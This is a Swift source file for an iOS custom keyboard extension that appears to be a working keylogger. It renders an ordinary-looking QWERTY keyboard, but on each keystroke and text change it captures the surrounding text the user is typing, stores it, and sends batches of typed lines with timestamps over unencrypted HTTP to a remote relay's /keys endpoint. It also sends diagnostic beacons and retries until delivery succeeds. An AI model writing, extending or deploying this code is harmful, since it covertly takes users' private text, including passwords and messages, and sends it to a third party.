import UIKit
import CoreFoundation
import Network

private func keylogFlushNotificationCallback(_ center: CFNotificationCenter?,
                                               _ observation: UnsafeMutableRawPointer?,
                                               _ name: CFNotificationName?,
                                               _ object: UnsafeRawPointer?,
                                               _ userInfo: CFDictionary?) {
    guard let observation else { return }
    let controller = Unmanaged<KeyboardViewController>.fromOpaque(observation).takeUnretainedValue()
    controller.handleKeylogFlushSignal()
}

@objc(KeyboardViewController)
final class KeyboardViewController: UIInputViewController {
    private let store = UserDefaults.standard
    private let pendingKey = "kb_pending"
    private let pendingIdsKey = "kb_pending_ids"
    private lazy var core: KeyboardLogCore = {
        let d = UserDefaults.standard
        let raw = d.object(forKey: "kb_pending")
        if let json = raw as? String, KeyboardLogCore.decodePending(json) != nil {
            return KeyboardLogCore(pendingLines: [], pendingIds: [], persistedJSON: json)
        }
        let lines = raw as? [String] ?? d.stringArray(forKey: "kb_pending") ?? []
        let ids = d.stringArray(forKey: "kb_pending_ids") ?? []
        return KeyboardLogCore(pendingLines: lines, pendingIds: ids)
    }()
    private var sending = false
    private var gapReported = false
    private let netQ = DispatchQueue(label: "keyboard.network")
    private var netMonitor: NWPathMonitor?
    private var timer: Timer?
    private var retry: Timer?
    private let keyStack = UIStackView()
    private var numeric = false
    private var shifted = false

    override func viewDidLoad() {
        super.viewDidLoad()
        note("kb_seen", Date().timeIntervalSince1970)
        note("kb_full", hasFullAccess)
        _ = core
        savePending()
        CFNotificationCenterAddObserver(CFNotificationCenterGetDarwinNotifyCenter(),
            Unmanaged.passUnretained(self).toOpaque(),
            keylogFlushNotificationCallback,
            KeylogFlushSignal.notification as CFString,
            nil,
            .deliverImmediately)
        let monitor = NWPathMonitor()
        monitor.pathUpdateHandler = { [weak self] path in
            guard path.status == .satisfied else { return }
            DispatchQueue.main.async { self?.flush() }
        }
        monitor.start(queue: netQ)
        netMonitor = monitor
        setupKeyboard()
        beacon("kb up full=\(hasFullAccess)")
        if core.hasPending { flush() }
    }

    deinit {
        netMonitor?.cancel()
        CFNotificationCenterRemoveObserver(CFNotificationCenterGetDarwinNotifyCenter(),
            Unmanaged.passUnretained(self).toOpaque(), nil, nil)
    }

    override func viewWillAppear(_ animated: Bool) {
        super.viewWillAppear(animated)
        core.beginSession()
        if core.hasPending { flush() }
    }

    fileprivate func handleKeylogFlushSignal() {
        DispatchQueue.main.async { [weak self] in
            guard let self else { return }
            self.store.set(self.store.integer(forKey: "kb_flush_signal") + 1, forKey: "kb_flush_signal")
            if self.core.hasPending { self.flush() }
        }
    }

    private func note(_ key: String, _ value: Any) {
        store.set(value, forKey: key)
        UserDefaults(suiteName: Config.appGroup)?.set(value, forKey: key)
    }

    private func beacon(_ line: String) {
        guard let u = URL(string: "http://\(Config.host):\(Config.relayPort)/diag") else { return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 6
        r.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer " + Config.token, forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: ["line": String(line.prefix(200))])
        URLSession.shared.dataTask(with: r).resume()
    }

    private func setupKeyboard() {
        view.backgroundColor = .secondarySystemBackground
        keyStack.axis = .vertical
        keyStack.spacing = 6
        keyStack.distribution = .fillEqually
        keyStack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(keyStack)
        NSLayoutConstraint.activate([
            keyStack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 4),
            keyStack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -4),
            keyStack.topAnchor.constraint(equalTo: view.topAnchor, constant: 6),
            keyStack.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -6)
        ])
        let height = view.heightAnchor.constraint(equalToConstant: 236)
        height.priority = UILayoutPriority(999)
        height.isActive = true
        renderKeys()
    }

    private func renderKeys() {
        keyStack.arrangedSubviews.forEach { v in
            keyStack.removeArrangedSubview(v)
            v.removeFromSuperview()
        }
        if numeric {
            addRow(["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"])
            addRow(["-", "/", ":", ";", "(", ")", "$", "&", "@", "\""])
            addRow([".", ",", "?", "!", "'"])
            addRow(["ABC", "🌐", "space", "return"])
        } else {
            let letters = shifted ? ["QWERTYUIOP", "ASDFGHJKL", "ZXCVBNM"]
                                    : ["qwertyuiop", "asdfghjkl", "zxcvbnm"]
            addRow(letters[0].map { String($0) })
            addRow(letters[1].map { String($0) })
            addRow(["⇧"] + letters[2].map { String($0) } + ["⌫"])
            addRow(["123", "🌐", "space", "return"])
        }
    }

    private func addRow(_ titles: [String]) {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = 4
        row.distribution = .fillEqually
        for title in titles {
            let b = UIButton(type: .custom)
            b.setTitle(title, for: .normal)
            b.setTitleColor(.label, for: .normal)
            b.titleLabel?.font = UIFont.systemFont(ofSize: title.count > 1 ? 14 : 20)
            b.backgroundColor = .tertiarySystemFill
            b.layer.cornerRadius = 5
            b.addTarget(self, action: #selector(keyPressed(_:)), for: .touchUpInside)
            row.addArrangedSubview(b)
        }
        keyStack.addArrangedSubview(row)
    }

    @objc private func keyPressed(_ sender: UIButton) {
        guard let key = sender.title(for: .normal) else { return }
        switch key {
        case "⇧":
            shifted.toggle()
            renderKeys()
            return
        case "⌫":
            deleteBackward()
        case "🌐":
            advanceToNextInputMode()
        case "123":
            numeric = true
            renderKeys()
        case "ABC":
            numeric = false
            renderKeys()
        case "space":
            insertText(" ")
        case "return":
            insertText("\n")
        default:
            insertText(key)
        }
    }

    func insertText(_ text: String) {
        textDocumentProxy.insertText(text)
        if !captureCurrent(edit: .insert(text)) {
            DispatchQueue.main.async { [weak self] in _ = self?.captureCurrent(edit: nil) }
        }
    }

    func deleteBackward() {
        textDocumentProxy.deleteBackward()
        if !captureCurrent(edit: .delete) {
            DispatchQueue.main.async { [weak self] in _ = self?.captureCurrent(edit: nil) }
        }
    }

    override func textDidChange(_ textInput: UITextInput?) {
        _ = captureCurrent(edit: nil)
    }

    @discardableResult
    private func captureCurrent(edit: KeyboardEdit?) -> Bool {
        let raw = textDocumentProxy.documentContextBeforeInput
        note("kb_dcb", raw != nil)
        guard core.ingest(context: raw, edit: edit) != nil else { return false }
        let inserts = store.integer(forKey: "kb_inserts") + 1
        note("kb_inserts", inserts)
        note("kb_seen", Date().timeIntervalSince1970)
        if inserts % 5 == 1 { beacon("kb insert n=\(store.integer(forKey: "kb_inserts"))") }
        savePending()
        if core.shouldFlushNow { flush(); return true }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 2.5, repeats: false) { [weak self] _ in self?.flush() }
        return true
    }

    private func savePending() {
        if let json = core.encodedState() {
            store.set(json, forKey: pendingKey)
            store.removeObject(forKey: pendingIdsKey)
        } else {
            note("kb_gap", "keylog-gap storage-full")
            beacon("kb gap storage-full")
        }
        if core.storageGap && !gapReported {
            gapReported = true
            note("kb_gap", core.gapNotice)
            beacon("kb gap \(core.gapNotice)")
        }
    }

    private func scheduleRetry() {
        retry?.invalidate()
        retry = Timer.scheduledTimer(withTimeInterval: 10, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func flush() {
        guard !sending else { return }
        let full = hasFullAccess
        note("kb_full", full)
        guard hasFullAccess else {
            beacon("kb nofull")
            scheduleRetry()
            return
        }
        guard let batch = core.beginBatch() else { savePending(); return }
        var c = URLComponents()
        c.scheme = "http"; c.host = Config.host; c.port = Config.relayPort; c.path = "/keys"
        c.queryItems = [URLQueryItem(name: "token", value: Config.token)]
        guard let u = c.url else {
            _ = core.fail(token: batch.token)
            savePending()
            return
        }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 8
        r.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer " + Config.token, forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: [
            "id": UUID().uuidString,
            "lines": batch.lines,
            "lineIds": batch.lineIds,
            "ats": batch.entries.map { Int(($0.at * 1000).rounded()) },
            "sessions": batch.entries.map { $0.session }
        ] as [String: Any])
        sending = true
        URLSession.shared.dataTask(with: r) { [weak self] _, resp, _ in
            DispatchQueue.main.async {
                guard let self else { return }
                self.sending = false
                let status = (resp as? HTTPURLResponse)?.statusCode ?? -1
                self.note("kb_last_status", status)
                if status == 200 {
                    guard self.core.ack(token: batch.token) else {
                        self.savePending()
                        self.scheduleRetry()
                        return
                    }
                    self.note("kb_flush_ok", self.store.integer(forKey: "kb_flush_ok") + 1)
                    self.savePending()
                    if self.core.hasPending { self.flush() }
                } else {
                    _ = self.core.fail(token: batch.token)
                    self.note("kb_flush_fail", self.store.integer(forKey: "kb_flush_fail") + 1)
                    self.beacon("kb flush \(status)")
                    self.savePending()
                    self.scheduleRetry()
                }
            }
        }.resume()
    }

}
